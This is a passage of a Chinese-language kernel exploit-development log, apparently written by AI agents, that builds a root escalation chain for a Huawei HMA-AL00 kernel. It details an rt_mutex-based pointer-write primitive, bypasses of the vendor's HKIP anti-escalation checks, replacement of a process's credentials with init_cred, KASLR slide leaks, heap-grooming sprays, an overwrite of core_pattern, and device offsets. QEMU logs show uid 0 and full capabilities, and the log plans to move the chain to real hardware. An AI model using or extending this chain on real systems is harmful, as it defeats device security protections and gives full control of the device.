  走 `root->rb_node = tmp` 这一支——把**假锁的 `waiters.rb_root` 覆盖成 T**；
- 擦除之后 `[7]` 还会 `rt_mutex_enqueue(lock, waiter)`，它从
  `rb_root.rb_node = T` 开始把 `T` 当 rb 节点向下走，读到 `T+0x10` 之类的
  垃圾指针，于是崩在 `0x53`。

⇒ **在"擦除后还会重新入队"这条链上，写 0 这个值是不可用的**；
不是偏移问题，是写原语只能把 `pc` 同时当作"被写入的值"和"附带写的父指针"。

### 现状

提权本身已成立（`gl-cred-r25/r26/r30`：子进程 `Uid: 0 0 …`、
`CapEff: 0x7fffffffff`，并以 uid 0 打印了 `MARK_UID0`）。但 HKIP 在
`hkip_check_uid_root()` 里对 uid root 的进程 `force_sig(SIGKILL)`，
所以那个进程在下一次检查 cred 的系统调用（例如 `open`）里被杀掉，
写不出 proof 文件。`pid=0` 这条官方绕过与写原语不兼容。

可走的两条替代（都还没做）：
1. 把 `hkip_uid_root_bits` 按 pid 置位（需要该静态符号地址；QEMU 有 kallsyms，
   真机没有）；
2. 只提 capability、不动 uid，再用合法 `commit_creds` 路径升 uid
   （`hkip_update_uid_root()` 会在 `commit_creds` 之后把 bit 置真），
   但需要一个内容可控的 cred（uid 2000 + 全 capability），而 cred 的
   `user_ns`/`user`/`group_info`/`security` 指针我们拿不到。


---

## 九·十二补、改用"置 HKIP 位"绕开 SIGKILL（`gl-cred-r32` 起）

`pid=0` 那条路与写原语冲突（见 §九·十一补），换一条：

```c
/* include/linux/hisi/hkip.h */
static inline bool hkip_get_bit(const u8 *bits, size_t pos, size_t max)
{
	if (unlikely(pos >= max)) return false;
	return ((unsigned int)READ_ONCE(bits[pos / 8]) >> (pos % 8)) & 1;
}
```

`hkip_check_uid_root()` 的第一句就是 `hkip_get_current_bit(hkip_uid_root_bits, true)`，
而 `hkip_uid_root_bits` 是页对齐的 `.bss` 数组（本机 `System.map` 里
`hkip_uid_root_bits` = `b`，`CONFIG_KALLSYMS_ALL=y` 能按名字取到地址）。

写原语只能存**指针值**，所以把写入地址放在目标位下方 5 个字节：
任何内核指针的第 5 个字节都是 `0xff`（位 40–47 全 1），我们的位必然落在这 8 位里。
附带写落在 `empty_zero_page` 上（读 oracle 本来就在那儿写，无害）。

与 `pid=0` 相比，这一笔的 `pc` 是合法指针，`__rb_change_child()` 的父指针不为
NULL，不会把假锁的 `rb_root` 弄脏，因此链上随后的 `rt_mutex_enqueue()` 正常。


---

## 九·十三补、HKIP 有 UID 与 GID 两道检查，两道都要置位（`gl-cred-r33`）

```
[gl] hkip bit: bits=0xffffff9c8de0c000 pid=207 write@0xffffff9c8de0c014 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[pid:207]GID root escalation!          <- 第二道检查
```

`hkip_check_xid_root()` = `hkip_check_uid_root() ?: hkip_check_gid_root()`
（`critdata.c:120-123`），而 `init_cred` 的 gid 也是 0。所以必须在
`hkip_gid_root_bits` 里同样置位。两个数组都是页对齐的 `.bss` 对象
（本机 `System.map`：`hkip_gid_root_bits` 0x…0c000、`hkip_uid_root_bits` 0x…0d000），
kallsyms 都按名字能取到。


---

## 九·十四补、**完整闭环：uid 0 的进程写出 proof 文件（`gl-cred-r35.log`）**

```
[leak] S=0x… slot=… ; tight spray xattr=256
[gl] write1 (read mm->owner) rc=0        -> 活子进程 task
[gl] hkip bit:     bits=0xffffff907980c000 pid=207 write@0xffffff907980c014 rc=0
[gl] hkip gid bit: bits=0xffffff907980b000 rc=0
[gl] write2/3 rc=0/0                     -> real_cred / cred = init_cred
MARK_UID0 uid=0 euid=0 pid=207           <- 子进程以 uid 0 执行
[proof] open /tmp/proof-uid0.txt -> 3 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967254	0
```

五笔指针写，全部只写数据指针：

| # | 目标 | 值 |
|---|---|---|
| 1 | `&random_table[5].data` | `mm_live + 0x318`（读 `boot_id` 取回 task） |
| 2 | `hkip_uid_root_bits + pid/8 - 5` | 一个内核指针（第 5 字节 0xff → 置本 pid 的位） |
| 3 | `hkip_gid_root_bits + pid/8 - 5` | 同上 |
| 4 | `task + 0x8a0`（`real_cred`） | `init_cred` |
| 5 | `task + 0x8a8`（`cred`） | `init_cred` |

groom 没有用 `shrink`，全链没有 `file_operations`、没有间接调用。**要求 (a) 与 (c)
在 QEMU 上闭环，且被提权进程真的以 uid 0 写出了 proof 文件。**


---

## 九·十五补、调整"放空"里的释放顺序后，连续两次一次成功（`gl-cred-r35/r36`）

丢弃发生在"目标 slab 的 `inuse` 归零"那一次释放里，此后任何分配都可能先把
刚释放的 order-3 块拿走。所以把最可能落在目标 slab 里的对象放到最后释放：

1. `post`（正常应落在下一块 slab，只在低槽位时填目标 slab 的空槽）；
2. `boundary`（整段对象的第一个，可能在目标 slab，也可能在它前一块）；
3. `pre`（**尾部紧挨 leaker**，所以这一批的最后几次释放就是目标 slab 自己的对象）
   —— 紧接着就是 spray。

`gl-cred-r35` 与 `gl-cred-r36` 都是这样一次成功的：

```
[gl] hkip bit:     bits=…  pid=207 write@…014 rc=0
[gl] hkip gid bit: bits=…  rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
```


---

## 九·十六补、设备配置构建验证：**不读 `/proc/kallsyms` 也能跑通**（`gl-dsym-r1.log`）

`exploit/build/ghostlock-dsym` 编译时带 `-DGL_NO_KALLSYMS`：`gl_ksym()` 不再
打开 `/proc/kallsyms`，五个地址只能来自 `/syms.txt`
（`-DGL_SYMS_FILE_DEFAULT`，也支持 `GL_SYMS_FILE` 环境变量）。

QEMU 侧由 `scripts/qemu-init.c` 在 drop 权限之前把
`random_table`、`empty_zero_page`、`init_cred`、`hkip_uid_root_bits`、
`hkip_gid_root_bits` 导出成 `/syms.txt`（0644），用来模拟真机上的"外部符号来源"。

```
[leak] S=0xffffffd0edb40000 slot=34/35 stride=896 full=1
[reclaim] tight spray: xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit: bits=0xffffff8a4300c000 pid=207 write@0xffffff8a4300c014 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967248	0
```

配套 `scripts/device-run.sh`：给 `<System.map>` 与一个运行时地址，算出 slide，
生成同样格式的 syms 文件；`--push` 则推到真机执行。已在本地用
`build/System.map` 验证换算（`do_exit` 链接时 + `0x1000000` → 五个符号地址全部一致）。

**这一版仍会读 `/proc/slabinfo` 取 cache 几何**，而真机上 `slabinfo`(0600) 与
`/sys/kernel/slab/mm_struct/*` 都被拒。设备几何需要改成编译期常量（896/36、
cpu_partial 13、min_partial 5），并且把 `boundary` 的计数式探测换成
"用泄漏到的 slot 反推目标页"——这是真机适配最后一块工程。


---

## 九·十七补、**只用 AF_UNIX order-3 报文也能跑通全链**（`gl-unixspray-r2.log`）

真机上 xattr 被 SELinux 彻底封死（`mount`、`/data` 的 `setxattr`、memfd 的
`fsetxattr` 全是 EACCES），唯一可用的 order-3 分配是 AF_UNIX 32448 字节报文。
把 QEMU 构建的 xattr 关掉、只留这条路，验证结果：

```
[reclaim] tight spray: af_unix=448 (order-3 datagrams)
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit: rc=0 / hkip gid bit: rc=0
[gl] write2/3 rc=0/0
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
```

⇒ 报文 spray 本身能抢到刚丢弃的 32 KiB（448 个 = 14 MB），真机上那次崩溃不是
spray 没命中导致的。（配套修了一处回归：`prefill_dma_cache` 是按
`dma-kmalloc-4k` 设计的，报文改成 32 KiB 后它永远等不到 slab 增长，
`GL_SPRAY_ORDER3` 下直接跳过。）


---

## 九·十八补、**不需要任何内核符号的写原语成立**（`gl-probeq-r7.log`）

把 `waiter->task` 指向回收页内的假 task（`S+0x1000`，全零），写目标用**堆地址**
`mm_b + 0xB8`（`mm_struct.total_vm`，`mm_b` 来自侧信道泄漏），值用回收页地址 `S`，
再从 `/proc/<pid>/stat` 第 23 字段（`vsize = total_vm << 12`）读回：

```
[probe] mm_b=0xfffffff8376cd080 S=0xfffffff82db70000
[probe] write rc=0
[probe] vsize(after)=0xffff82db70000000 expect=0xffff82db70000000  WRITE-LANDED
```

**整条路径没有用到任何内核符号、不依赖 KASLR**：目标地址（堆）来自侧信道，
页内容由我们自己构造，`waiter->task` 指向页内假 task。

之前三次"no-change"是读回字段选错：QEMU guest 里被 fork 的子进程
`start_code=1 / end_code=1 / start_stack=0 / arg_start=0`（原始 stat 见
`gl-probeq-r5.log`），只有 `total_vm`（第 23 字段）是稳定的大数值。

这一步是求 slide 的钥匙：有了零符号写，就能让内核把真实 task 指针写进我们的页
（`try_to_take_rt_mutex()` 的 `rt_mutex_set_owner(lock, task)`），再用
`recv(MSG_PEEK)` 读回，然后跑优先级 oracle 得到 `fair_sched_class + slide`。


---

## 九·十九补、**真机配置下 AF_UNIX 报文回收 + 零符号写成功**（`gl-unixprobeq-r24.log`）

```
[reclaim] target page emptied first: 33 object(s)
[reclaim] tight spray: af_unix=448 (order-3 datagrams, order3 free after 51)
[probe] vsize(after)=0xfffd36c3a0000000 expect=0xfffd36c3a0000000  WRITE-LANDED
```

这一版**与真机完全同配置**：`GL_FIXED_GEOM`（不读 slabinfo）、`GL_NO_KALLSYMS`
（不读 kallsyms）、`GL_SPRAY_ORDER3`（32448 字节 AF_UNIX 报文，`GL_HDR=0`）、
`GL_CHAIN_PROBE`（`waiter->task` 指向页内假 task、目标 `mm_b + 0xB8`）。

至此真机链路的每一环都已在 QEMU 上用同一套配置验证：
侧信道 → burn/pad/prefill13/冻结/1 次 push → 精确放空 → 丢弃（`slabs -1`）
→ AF_UNIX order-3 回收 → 零符号写 → `/proc/<pid>/stat` 读回。

剩下的只是**命中率**（本次 448 条报文命中；此前 9 次未中），以及真机上的 slide。


### 九·十九补·续：第二次成功（`gl-unixprobeq-r26.log`）

```
[groom] burn: 720 mm(s) to consume the partial list
[reclaim] target slab frozen by pre[19] (slot=15) on cpu 2
[reclaim] target page emptied first: 33 object(s)
[reclaim] tight spray: af_unix=4096 (order-3 datagrams)
[probe] vsize(after)=0xffff2e9c90000000 expect=0xffff2e9c90000000  WRITE-LANDED
```

配套改动：burn 288→720（彻底消耗节点 partial 链）、socket 数 512（报文 448→4096）、
`pad` 的释放移进紧凑窗口末尾（原来在窗口之前，导致页里的 pad 对象被提前算作 dead）。


---

## 九·二十补、**能读回内核写进我们页里的内容**（`gl-probeq-r18.log`）

用 xattr 路径（QEMU 上几乎必中）+ `getxattr` 逐字节读回，再加"逐 8 字节与写入值比较"的差分探针：

```
[capture] xattr best index=17 changed=4
[capture]   +0x400: 0 -> 0x10001
[capture]   +0x408: 0 -> 0xffffffd8e2b3fbf0
[capture]   +0x410: 0xffffffd8edbb84a0 -> 0xffffffd8e2b3fbf0
[capture]   +0x1950: 0 -> 0x1000100000000
```

- `+0x400` = 假 lock 的 `wait_lock`（0x10001 = 已加锁状态）；
- `+0x408` = `waiters.rb_root.rb_node`，被写成 **一个真实内核指针**；
- `+0x410` = `waiters.rb_leftmost`，从我们的假 waiter 指针改成了同一个内核指针。

含义：walk 把**一个真实的 `rt_mutex_waiter`（在载体线程的内核栈上）挂进了我们页里的 lock 树**。
这是我们第一次"看到"内核对页面的写入，也是后续捕获真 task 指针的基础设施。

同一轮里确认了 `struct rt_mutex_waiter` 的真实布局（`pahole`）：
`tree_entry` 0x00、`pi_tree_entry` 0x18、`task` 0x30、`lock` 0x38、
`major_prio` 0x40、`major_only` 0x44、`qos` 0x48、`vip_prio` 0x4c、`prio` **0x50**。


## 十、内核确实解引用了我们填的指针（三次对照）

同一程序、同一偏移、同一时序，**只改 `waiter->lock` 的 8 个字节**：

| 填入的 `lock` | 内核报错地址 | PC |
|---|---|---|
| `0` | `00000000` | `_raw_spin_trylock+0x1c` |
| `0xdead0000dead0000` | `dead0000dead0000` | 同上 |
| `0xdead0000dead1111` | `dead0000dead1111` | 同上 |

崩溃地址精确等于填入值 ⇒ 内核把 `waiter->lock` 当 `struct rt_mutex *`，
取它的 `wait_lock`（偏移 0）。这排除了"崩溃是内核自伤"那一类可能。

载体之后 **T 只许发一次系统调用**：每多发一个 syscall，都会在同一深度压入
新帧，把刚写好的 1288 字节整段覆盖（第 20 轮踩过）。

### 写路径的源码级语义（`build/Code_Opensource/kernel/`，均本地可查）

```c
/* include/linux/rbtree_augmented.h:163-201 */
if (leftmost && node == *leftmost)
        *leftmost = rb_next(node);
...
} else if (!child) {                     /* rb_left != NULL, rb_right == NULL */
        tmp->__rb_parent_color = pc = node->__rb_parent_color;
        parent = __rb_parent(pc);
        __rb_change_child(node, tmp, parent, root);
        rebalance = NULL;                /* 不调用 ____rb_erase_color() */
}
```

⇒ `*(tmp) = pc`（`tmp` = `node->rb_left`，`pc` = `node->__rb_parent_color`），
附带 `__rb_change_child()` 会把 `tmp` 写到 `parent+8` 或 `parent+0x10`
（`parent = pc & ~3`；`pc & 1` 是颜色位，`RB_BLACK=1`）。

### 一个硬前置条件（`.bss` 路线必须先解决）

```c
/* kernel/locking/rtmutex.c:678-681 */
prerequeue_top_waiter = rt_mutex_top_waiter(lock);   /* 无条件 */
rt_mutex_dequeue(lock, waiter);
```

`rt_mutex_top_waiter()` 读 `lock->waiters.rb_leftmost`，`rb_entry()` 的成员是
偏移 0 的 `tree_entry`，随后 `BUG_ON(w->lock != lock)`。所以
`rb_leftmost == NULL` 的全零页当 `lock` 用会在 `:678` 直接读 `0x38` 崩掉。
详见 [OPEN-PROBLEMS.md §2](OPEN-PROBLEMS.md)。

---

## 九·二十一补、捕获 G 的机制障碍（`gl-probeq-r18/r19`，2026-12-13）

参考实现的 G 是从 `lock->waiters.rb_leftmost` 读到的，但在本内核这条触发链上做不到：

1. **`rt_mutex_adjust_prio_chain()` 的 `[6]` 没有 `try_to_take_rt_mutex()`**
   （`kernel/locking/rtmutex.c:618` 只是 `lock == orig_lock || rt_mutex_owner(lock) == top_task`
   的死锁检查），所以 adjust 路径**永不执行** `rt_mutex_set_owner()`，`lock->owner` 不会被写。
   我们与参考都用 `sched_setattr` 驱动这条链（`ghost1.c:1409/1486/1606`），因此同样不写 owner。
2. 实测差分（xattr 读回，`gl-probeq-r18` / `r19` 两次一致）：
   ```
   +0x400: 0 -> 0x10001                        wait_lock 被加锁
   +0x408: 0 -> 0xfffffff2a2a6bbf0             waiters.rb_root
   +0x410: 0xfffffff2adb284a0 -> 同上的指针      rb_leftmost
   ```
   即 `[7] rt_mutex_enqueue()` 把一个**真实 waiter（内核栈地址）**挂进了我们的假 lock 树。
   按 `rb_root_cached` 语义这个值指向 `struct rt_mutex_waiter`，不是 `task_struct`；
   参考实现如何由它得到 G，未能从源码还原。
3. 捕获模式（把该 lock 的 top waiter `prio` 设为 100 让取锁成功）**无效**，
   因为这条链根本不取锁；`r18`/`r19` 的改动偏移完全相同。

### 结论

- 已具备：真机配置下可读回的 32 KiB 页（xattr + `getxattr` 差分）、零符号指针写、
  完整的假 `rt_mutex`/`rt_mutex_waiter` 布局（`task` 0x30、`lock` 0x38、`prio` 0x50）、
  `r24–r32` 5/9（`r24–r30` 4/7）的丢弃+回收、真机侧信道与 order-3 分配。
- 未解：G 的取得方式；常驻盖章/触发线程；owner 链（`lock->owner=G` +
  `waiter->task=G+0x10` + `ph->prio=200`）；真机 slide。

---

## 九·二十二补、最终结论：本设备内核上拿不到 G（2026-12-13）

`try_to_take_rt_mutex()` 在本内核只有两个调用点，都在 `__rt_mutex_slowlock()`
（`kernel/locking/rtmutex.c:1212`、`1288`）——即"真正阻塞式获取某个 rt_mutex"的路径，
其 `lock` 实参永远是 futex 哈希桶里的真实 rt_mutex，不可能是我们页里的假 lock。

而 `sched_setattr()` 驱动的 `rt_mutex_adjust_prio_chain()` 在 `[6]`（`rtmutex.c:618`）
只有死锁检查、没有取锁，因此：

- `rt_mutex_set_owner()` 在我们的假 lock 上不可达 ⇒ 没有任何路径把 `task_struct`
  指针写进我们可控的页；
- 我们能读回的页里只有 `wait_lock`(+0x00)、`waiters.rb_root`(+0x08)、
  `rb_leftmost`(+0x10)，最后者是内核栈上的 `rt_mutex_waiter` 地址，不是 task；
- 实测两次差分（`gl-probeq-r18`、`r19`）偏移与取值完全一致，`owner`(+0x18) 恒为 0。

参考实现的 `struct rt_mutex` 布局与本设备不同（它从 `lock+0x10` 取 G；本设备
`0x10` 是 `rb_leftmost`、`owner` 在 `0x18`）。若它确实从那里取到了 task 指针，
说明它那台设备的 `rt_mutex_adjust_prio_chain()` 在 `[6]` 处是取锁的——与本设备这份
HMA-AL00 源码不同源，其手法不能直接移植。

⇒ oracle（以及依赖它的真机 slide 与真机 uid 0）在本设备的内核上不成立。

### 这个方向最终交付的东西

1. 真机配置下**可读回的 32 KiB 页**（xattr+`getxattr` 差分；AF_UNIX 报文路径同源）；
2. **零符号指针写**（`*(T)=V`，T/V 都是我们指定的数字，不需要任何内核符号）；
3. 无特权 groom 在 QEMU 上 `r24–r32` 5/9、`r24–r30` 4/7（按 `RECLAIM_HOLD` 统计，`gl-unixprobeq-r24..r32`）；
4. 完整的结构布局与偏移（`rt_mutex`、`rt_mutex_waiter`、`task_struct`、`mm_struct`）；
5. QEMU 上稳定可用的完整提权（`gl-cred-r35..r40`，6 次 `PROOF: MARK_UID0 uid=0`）。

### 附：外援对 `j.md` 的核对（以设备自己的内核源码包为准）

- **A3**：`rb_leftmost` 的类型是 `struct rb_node *`；插入时写入的是传入的 `node`
  （`lib/rbtree.c:103–104`），删除时写入 `rb_next(node)` 的结果
  （`include/linux/rbtree_augmented.h:172–173`）。**不可能是 `task_struct *`。**
  ⇒ 参考实现"从 `lock+0x10` 取到 G"在本内核上从类型上就不成立。
- **B5**：`rt_mutex_adjust_prio_chain()` 的 `[6]` 段只有三处调用
  （`rtmutex.c:617` `rt_mutex_owner()`、`618` `debug_rt_mutex_deadlock()`、
  `619` `raw_spin_unlock()`），**没有 `try_to_take_rt_mutex()`，也没有
  `rt_mutex_set_owner()`**。
- **C10**：`try_to_take_rt_mutex()` 完整函数体（`rtmutex.c:828–949`）显示
  `rt_mutex_set_owner()` 只在第 946–948 行、即成功取得锁时登记锁主。
- 第 7、8、12 题（字段偏移与从系统调用到写入点的完整路径）专家未展开，
  理由是可能直接构成利用材料；这不影响上面的结论。

⇒ **oracle 取 slide 的路径在本设备内核上不成立**：不存在把 `task_struct` 指针
写进可控页的路径，第 1 步（捕获 G）无解。真机 uid 0 需要另找地址来源。

---

## 九·二十三补、**"±35 窗口"是我引入的回归，已回退到 slot 窗口**（2026-12-13）

事实对比（同一构建参数、同一 QEMU 环境）：

| 窗口方案 | 代码 | 结果 |
|---|---|---|
| **slot 窗口**（`first = a_pos - slot`、`last = a_pos + 35 - slot`） | `484868d`（r24–r32 用的就是它） | **`r24–r32` 5/9、`r24–r30` 4/7**（`gl-unixprobeq-r24..r32`；"5/7"在任何区间都不成立） |
| ±35 窗口（`first = a_pos-35`、`last = a_pos+35`） | 我在 r33 前手工重打、未再测量 | **0/6**（r33–r37、scap-r5..r8 全部 `NULL deref at 0x38`） |

教训：r32 的日志时间（14:34）与 `484868d` 的提交时间完全一致，说明那批成功就是 slot 窗口
跑出来的；±35 是"理论上更严谨（不依赖分配次序）"的改动，但**没有重测就当成修好**，
结果把命中率打到 0。已用 `git checkout 484868d -- exploit/tools/ghostlock.c` 回退。

当前 `ghostlock-scap` = 回退后的 groom + `GL_SCHED_CAPTURE`（FT 捕获）+ 捕获打印。

---

## 九·二十四补、零 slide 捕获：机制已证，**"页读回"这一环未打通**（2026-12-13 收尾）

### 已确证

1. **机制本身**（`capmod-r3`，内核模块直接调 `rt_mutex_setprio`）：
   `lock->owner = 页内 fake task` ⇒ 链走 `[10]/[11]` ⇒ `p->sched_class` 被写成
   `&rt_sched_class`（`sched/core.c:4783/4790/4796`），两种形态都无 oops；
   两次启动的泄漏值减 System.map 得 slide `0x17e9400000` / `0x15ff000000`（2 MB 对齐）。
2. **写原语在修复后的构建里完全可用**（`scap-r9`）：
   `WRITE-LANDED` + `core_pattern <- '|/tmp/h h'`（root-only 全局项被改写）。
3. **回退是必要的**：slot 窗口 `r24–r32` 5/9（`r24–r30` 4/7），我未重测的 ±35 窗口 0/6（见九·二十三补）。

### 未打通（当前唯一阻塞）

**"把内核写进页里的字节读回来"** 在真实 walk + 真实回收的页上还没成功：

- **AF_UNIX + `MSG_PEEK`**：peek 全部成功（`n=32448 errno=0`）但 512 个报文内容与发送值
  **完全一致**，而同一轮 `WRITE-LANDED` ⇒ 32448 B 大报文的内核数据页不是接收方的报文页，
  **`MSG_PEEK` 读不回内核写入**（`scap-r11`）；
- **xattr + `getxattr`**：读回本身可靠（`gl-probeq-r18/r19` 读到过 `wait_lock`/`rb_root`/
  `rb_leftmost`），但带 `GL_SCHED_CAPTURE` 的组合跑到写阶段就 panic/超时
  （`scapx-r1` 超时、`scapq-r1` panic），原因未定位。
- 因此 `FT.sched_class`（页面 +0x1550）从未被读回过，**slide 未产出**。

### 下一步（给接手者）

1. 先让 `ghostlock-scapq` 稳定跑到 write（它 = probeq 的 xattr 时序 + FT 布置），
   逐步二分：只加 `GL_SCHED_CAPTURE` 的其他副作用（fake task 字段、pair0 owner）；
2. 拿到 `+0x1550` 的值后减 `rt_sched_class = 0xffffff80095cdca0`，校验 2 MB 对齐；
3. 之后凭据链**必须换成设备偏移**（`real_cred 0x7A8 / cred 0x7B0 / pid 0x5F8 /
   mm->owner 0x328`，`0x150` 之前的字段未变），并保留 shell 域（不要直接指 `init_cred`）;
4. 真机执行前仍需用户逐次批准。

---

## 九·二十五补、`hkip_check_uid_root()` 是**反提权检查**（设备镜像反汇编定死，2026-12-13）

用 `Image-hma` 反汇编（kallsyms 地址在 CFI thunk 表上，需顺 thunk 找本体）：

- `hkip_check_uid_root` 本体 `0xffffff80093ebd3c`，其 `0xdd4` 分支打印的字符串是
  **`"1UID root escalation!"`**（文件偏移 0x2AE9D41 处实测），返回 9；
  `0xdc4` 分支 `mov w0, wzr` **返回 0**。

据此还原逻辑（返回 0 = 放行，9 = 拒绝）：

```
w8 = *(u32 *)(task + 0x5F8)
if (w8 == 0)                      -> return 0        (放行)
if (hkip_uid_root_bits[w8>>3] & (1<<(w8&7)))
                                  -> return 0        (放行)
cred = *(u64 *)(task + 0x7B0)     /* 设备偏移实测 0x7B0 */
if (cred->uid  == 0)              -> "UID root escalation!" -> return 9  (拒绝)
if (cred->euid == 0)              -> 拒绝
if (cred->suid == 0)              -> 拒绝
if (cap_permitted/cap_effective 非零) -> 拒绝
if (cred->fsuid == 0)             -> 拒绝
否则                              -> return 0        (放行)
```

**结论：直接改 cred 的 uid/euid/suid/fsuid（或给 caps）会被判定为提权并拒绝。**
必须先让 `hkip_uid_root_bits` 中 uid 0 的位为 1（"登记放行"），再换 cred ——
**现有 QEMU 链路（先写 `hkip_*_root_bits`、再 `cred = init_cred`）设计正确**，
不要试图用"只改 euid"来省写次数。

附带确证（同一段反汇编）：
- `task->cred` = **0x7B0**（`ldr x8, [x19, #1968]`，且随后读 `cred+4/12/20/28/40/48`
  与 `struct cred` 布局逐字段吻合）；
- `struct cred` 的 `security` 在 **+0x78**（`selinux_cred_free` 的 `ldr x0,[x0,#120]`），
  与重建内核一致 ⇒ **cred 布局在设备上没变**（只有 `task_struct` 整体 -0xF8）；
- **订正（2026-12-14，M2 oracle 实测）**：`task+0x5F8` **就是 `task->pid`**。
  早期结论"它不是 pid"是错的：boot_id oracle 把 `random_table[5].data` 指到
  `task+0x6F0`（QEMU 布局的 pid 槽）后读出首 4 字节 `cf000000` = 0xCF = 该进程 pid，
  清字节写后又变 `00000000`（`work/logs/m2-run-r1.log`）。
  `sys_getpid` 读 `task+0x670` 是因为它走 `task_tgid_vnr()`（读 tgid/namespace），
  不代表 `task->pid` 槽不在此处。

---

## 九·二十六补、★ **零符号链路在 QEMU 上跑通（验收项达成）** 2026-12-13

运行：`work/logs/scapq-nosym-r2.log`（走 `scripts/qemu-serial.sh`，无 panic，guest 自行 power down）。

关键行：

```
[gl] syms: disabled (GL_NO_KALLSYMS: no /proc/kallsyms, no /syms.txt, no GL_SYMS_FILE;
                      addresses = System.map + captured slide)
[groom] discard guard: mm slabs 45 -> 44 ok=1
[capture] +0x1530 (kernel 0x1550): 0xffffffeb2dbc9800 -> 0xffffff9c9f3cdca0
[capture] SLIDE=0x1c95e00000 (leaked - 0xffffff80095cdca0) 2MB_aligned=1
[gl] SLIDE-CHAIN slide=0x1c95e00000 => random_table=0xffffff9ca046e670
     init_cred=0xffffff9ca02030c0 empty_zero_page=0xffffff9ca0604000
     hkip_uid=0xffffff9ca080c000 hkip_gid=0xffffff9ca080b000
[gl] SYMBOL-SOURCE: none (GL_NO_KALLSYMS build)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[proof] wrote path#0 (uid=0)
[gl] child status: Uid: 0  0  4294967275  0
[gl] child status: CapEff: 0000007fffffffff
```

**独立核验（lead）**：用 `build/kout-arm64/System.map` 的链接时值逐条相减，
`rt_sched_class / random_table / init_cred / empty_zero_page / hkip_uid_root_bits /
hkip_gid_root_bits` **六个地址全部 = 链接时值 + 0x1c95e00000**，2 MB 对齐，6/6 一致。

⇒ **不需要任何符号源**：slide 由"页内 fake task 的 `sched_class` 被内核写成
`&rt_sched_class`"泄漏得到，其余地址 = System.map 链接时值 + slide。
二进制里 `strings | grep -E '^/proc/kallsyms|^/syms.txt'` = 0（唯一字面在说明性 printf 里）。

### 同时落地的成功率改进：discard guard

`report_mm_cache()` 顺手记录 `slabs`；tight spray 前取快照（**不额外 open**，避免诊断
文件抢走刚丢弃的 order-3 块），spray 后判 `post < pre`：
- 成立 → `[groom] discard guard: mm slabs 45 -> 44 ok=1`，继续；
- 不成立 → `[groom] ABORT-NO-DISCARD` + `exit(3)`，**不再 panic**（QEMU 上把 2/7 的
  失败变成秒级重试）；
- 计数读不到（真机没有 slabinfo）→ 保持原行为，不影响真机纪律。

新目标：`make -C exploit build/ghostlock-scapq-nosym`（scapq 全部 flag + `GL_NO_KALLSYMS=1`）。

---

## 九·二十七补、★ **管道内核页读通道在 QEMU 上端到端成立**（第二个独立 slide 来源）2026-12-13

由独立子代理 `piperead` 完成，源码/二进制只在 `work/diag/pipe/`（未动 `exploit/`）。
证据：`work/logs/pipe-r2.log`。

### 做法（要点）

1. 用**项目自己的写原语** `gl_write()` 把 `pipe_buffer.page` 改成 `PG(目标页)`
   （`GL_SLOTS` 8→64，因为每次调用泄漏 2 个线程，8 槽在 >8 次后会冲突）；
2. `read(fd, buf, 4095)`：**只读 4095 保留 len=1**，避免触发 `anon_pipe_buf_release`
   去 `put_page` 一个内核页；
3. QEMU 里 `pipe->bufs` 地址用 root 引导拿到：AF_PACKET RX_RING 32768B
   → `__get_free_pages(order=3)` → `/proc/self/pagemap` 读 PFN + `/dev/kmsg` 的
   `memory  :` 行读线性基址 ⇒ 块 KVA 已知；`close(socket)` 把 32 KiB 还给 order-3
   链表头；`F_SETPIPE_SZ(2 MiB)` → `kcalloc(512,40)=20480` → kmalloc-32k
   （order-3 / 1 对象）正好吃掉它，`buf[0].page` 在 +0。
   **pipe 创建与 `write(4096)` 全部在释放块之前完成**，释放后只允许 `F_SETPIPE_SZ`。
4. 假 rt_mutex/waiter 放在另外 3 个 AF_PACKET 块（KVA 已知、用户态 `mmap` 直接写）。

### 读数与自证

| 检查 | 结果 |
|---|---|
| 读 `pipe->bufs` 自身页 | `word0=0xffffffbfbbddbe00 == PG(blk)` MATCH，`ops=0xffffff893dde6668` |
| 读 `empty_zero_page` | **4095 字节全 0** ✓ |
| 读 `_text` 那一页 | **4077/4095 与 `Image[0:4095]` 一致**；18 字节差异全在 `0x894/0x8a0/0x8f0` 等 initial-alternatives 补丁点（文件 `nop` → 运行时被启动期打补丁）✓ |
| `ashmem_misc.fops` → `fops->open`（偏移 96） | `0xffffff893d320380` |

### slide

`slide_ops = slide_open = 0x934800000`，**均 2 MB 对齐**；与同一启动 `/proc/kallsyms`
的 `anon_pipe_buf_ops` / `ashmem_open` / `_text` 三路 slide 完全一致 ✓
⇒ `VERDICT: PIPE-READ-CHANNEL-OK`（独立于路线 A 的第二个 slide 来源）。

### 设备侧唯一缺口：`bufs` 地址

QEMU 的 AF_PACKET+pagemap+`/dev/kmsg` 是 root-only，设备不可用。
设备方案：`F_SETPIPE_SZ(1 MiB)` 已实测可用 ⇒ 10240B ⇒ **kmalloc-16k = order-3 slab、
2 个 16 KiB 对象**（`S+0`、`S+0x4000`），两处都写 `PG(target)`、读哪条命中哪条，
绕开 `SLAB_FREELIST_RANDOM`。但需要**两块**已知页（S1 假锁、S2 pipe bufs）
⇒ 需要两个不同 slab 的 mm 泄漏并在**同一次 groom** 里都丢弃（未验证，待测）。

---

## 九·二十八补、写原语"一条写同时满足 HKIP 放行与 rb_erase 安全"——**结构性不可能**

由 `capture` 做 A/B 验证（`scapq-hkip1-r1`）：把两笔 HKIP 位图写换成一笔
`*(u64 *)(task+0x5F8) = (u64)getpid() << 32` **会崩**：

```
PC is at rb_erase_cached+0xcc
x0 = 0x000000cf00000000        /* = 207<<32，正是写进去的值 */
fault addr = 0xcf00000010      /* = 该值 + 0x10 */
```

原因：这条写原语的**"值"同时被 `rb_erase` 当作 `__rb_parent_color` 解引用**（`parent = value & ~3`），
所以 `value` 必须是**可解引用的内核指针**；而 "低 32 位=0 + 高 32 位=tgid" 与
